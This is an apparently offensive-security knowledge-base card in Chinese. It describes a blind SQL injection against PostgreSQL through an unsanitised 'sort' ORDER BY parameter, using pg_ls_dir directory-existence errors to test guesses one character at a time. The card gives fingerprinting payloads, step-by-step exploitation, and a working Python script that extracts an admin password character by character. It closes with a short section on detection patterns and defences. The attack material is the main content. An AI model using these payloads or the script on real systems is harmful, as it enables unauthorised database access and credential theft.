---
id: web-generic-sqli-postgres-pg-ls-dir-existence-boolean-oracle-order-by
title: PostgreSQL ORDER BY/表达式注入用 pg_ls_dir 目录存在性做布尔盲注 oracle：ascii(substring(password,pos,1))-猜测 作 substring 长度拼 /proc 路径，命中时路径存在、否则报错 404
type: scenario
domain: web
path: web/generic/sqli
technique: postgres-pg-ls-dir-existence-boolean-oracle-order-by
tags:
- web
- sqli
- postgresql
- blind
- oracle
- pg-ls-dir
- order-by
- injection
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1391
  verified_at: '2026-12-19T18:49:16+08:00'
  notes: 已对照原文核对：sort=current_database() 正常 / sort=abc() 404 / pg_ls_dir('/proc') 返回大量结果 / pg_ls_dir('/proca') 404 的指纹描述，以及原文脚本 sort=pg_ls_dir(concat('/proc',substring('a',1,ascii(substring(password,%d,1))-%d))),id 与 len(resp)>10000 判命中、字符表与 pos 1..49 均逐字一致；报错为 404 与原文一致。dedup 仅 related 无重复。
url: /docs/web/generic/sqli/web-generic-sqli-postgres-pg-ls-dir-existence-boolean-oracle-order-by/
draft: false
kb_aliases:
- pg_ls_dir 盲注 oracle
- pg_ls_dir concat substring ascii
- PostgreSQL 表达式盲注 404 oracle
- sort 参数 pg_ls_dir
- 目录存在性盲注
---

## 一句话结论

PostgreSQL 注入点（原文是搜索接口的 `sort` 参数被直接拼成 SQL 表达式/ORDER BY 项）无回显时，可用 `pg_ls_dir()` 的“目录存在则表达式正常、不存在则报错”做**布尔盲注 oracle**：把候选字符的差值 `ascii(substring(password,pos,1)) - 猜测ord` 当作 `substring('a',1,长度)` 的长度参数，再 `concat('/proc', ...)` 拼目录——差值为 0 时得到空串、拼回存在的 `/proc` 正常返回；否则拼出不存在的目录名报错（原文表现为 404）。逐位猜即可把数据逐字符拖出。原文脚本：`sort=pg_ls_dir(concat('/proc',substring('a',1,ascii(substring(password,%d,1))-%d))),id`。

## 原理

- **注入形态**：`sort` 参数值被直接拼进 `ORDER BY <sort>`（或 SQL 表达式位置）。表达式合法时正常返回列表；报错时接口 404（原文：`sort=abc()` → 404，`sort=pg_ls_dir('/proca')` → 404，`sort=pg_ls_dir('/proc')` → 正常返回大量结果）。`sort=current_database()` 正常返回可用来识别 PostgreSQL。
- **pg_ls_dir(path)**：PostgreSQL 内置列目录函数（返回 setof text）。目录不存在（或无权限）时抛错 → 表达式报错 → HTTP 404；存在则其返回值作为排序键正常执行 → 200。
- **构造按字符比较 oracle**：`concat('/proc', substring('a',1, ascii(substring(password,pos,1)) - c))`
  - `c` 是候选字符的 ASCII 码（脚本遍历 `ord(ch)`）；`substring(password,pos,1)` 是待猜字符；
  - 差值 == 0：`substring('a',1,0)` 返回空串 → `concat('/proc','')` = `'/proc'`（存在）→ 正常 200（原文脚本用 `len(resp) > 10000` 判命中）；
  - 差值 > 0：`substring('a',1,正数)` 返回 `'a'` → 拼出 `/proca` 之类不存在路径 → 报错 404；
  - 差值 < 0：PostgreSQL 对负长度 `substring` 直接报错（negative substring length）→ 也是 404。
  - 所以只有 `猜测 == 当前字符` 时响应正常。
- 用 `,id` 补第二排序键保证 ORDER BY 语法合法：`pg_ls_dir(...), id`。
- 脚本对 `pos=1..49`、字符表 `a-z0-9_!;~.` 逐个发送；命中就把该字符拼进答案。

## 触发条件

- 目标是 PostgreSQL，且当前数据库角色有权限执行 `pg_ls_dir`（通常为超级用户或被授予 `pg_read_server_files` 等角色）。
- 注入点位于 SQL 表达式 / ORDER BY 位置；函数报错与正常执行可在响应上区分（状态码 404 vs 200，或响应长度差异）。
- 可用 `concat()`/`substring()`/`ascii()` 构造上面这种“条件依赖字符串”的表达式。

## 利用步骤

1. 指纹：`sort=current_database()` 正常返回 → PostgreSQL；`sort=abc()` 报 404 → 该位置直接执行表达式且出错会中止查询。
2. 验证 oracle：`sort=pg_ls_dir('/proc')` 返回大量行；`sort=pg_ls_dir('/proca')` → 404。
3. 构造按字符比较 oracle：`sort=pg_ls_dir(concat('/proc',substring('a',1,ascii(substring(password,%d,1))-%d))),id`（第 1 个 `%d` 是位置，第 2 个 `%d` 是候选字符的 ASCII 码）。
4. 脚本遍历 pos / 候选字符，响应正常（长度大于阈值）即命中，记录该字符。
5. 拖完管理员密码后（原文解码得知明文）登录；之后可对其它目标复用同一 oracle 逐位读数据。

## PoC

```python
import requests

dic = list("abcdefghijklmnopqrstuvwxyz0123456789_!;~.")
ans = ''
for pos in range(1, 50):
    for c in dic:
        c = ord(c)
        data = {'search': 'admin',
                'sort': "pg_ls_dir(concat('/proc',substring('a',1,ascii(substring(password,%d,1))-%d))),id" % (pos, c)}
        resp = requests.post("http://target/search", data=data).text
        if len(resp) > 10000:      # ascii 差为 0 → 拼回 /proc 存在 → 正常返回
            ans += chr(c)
            print(ans)
            break
```

## 变体与关联

- 无回显时的其他 PostgreSQL 布尔 oracle：`(select ascii(substring(...))>n)` 条件真假造成的分页/内容差异、`pg_sleep()` 时间盲注、类型转换报错等；本卡特色是把“目录是否存在”当 oracle，不需要比较运算符或回显位。
- 同一函数族其他用法：`pg_ls_dir('/')`/`pg_read_file` 读文件（如 `[[web-generic-sqli-postgres-copy-to-program-rce]]`）；本卡只是借它的报错做条件判断，并不读取目录内容。
- 变体：前缀可换成任意确定存在/不存在的路径（如 `/tmp`、`/etc`）；`substring` 可换 `repeat` 等能随数值改变字符串的函数；也可把 `ascii(...)` 换成 `length(...)`、`strpos(...)` 等构造差值。

## 检测与防御

- 检测：SQL 日志/请求参数出现 `pg_ls_dir(`、`concat('/proc'`、`ascii(substring(`、`sort` 参数含函数名或括号；大量 404 与 200 交替的排序请求。
- 防御：`sort` 参数白名单化（列名映射到固定 ORDER BY 字段）；参数化查询；数据库账号非超级用户、撤销 `pg_read_server_files` 等文件权限；统一错误页，避免以状态码/错误页暴露表达式是否报错。
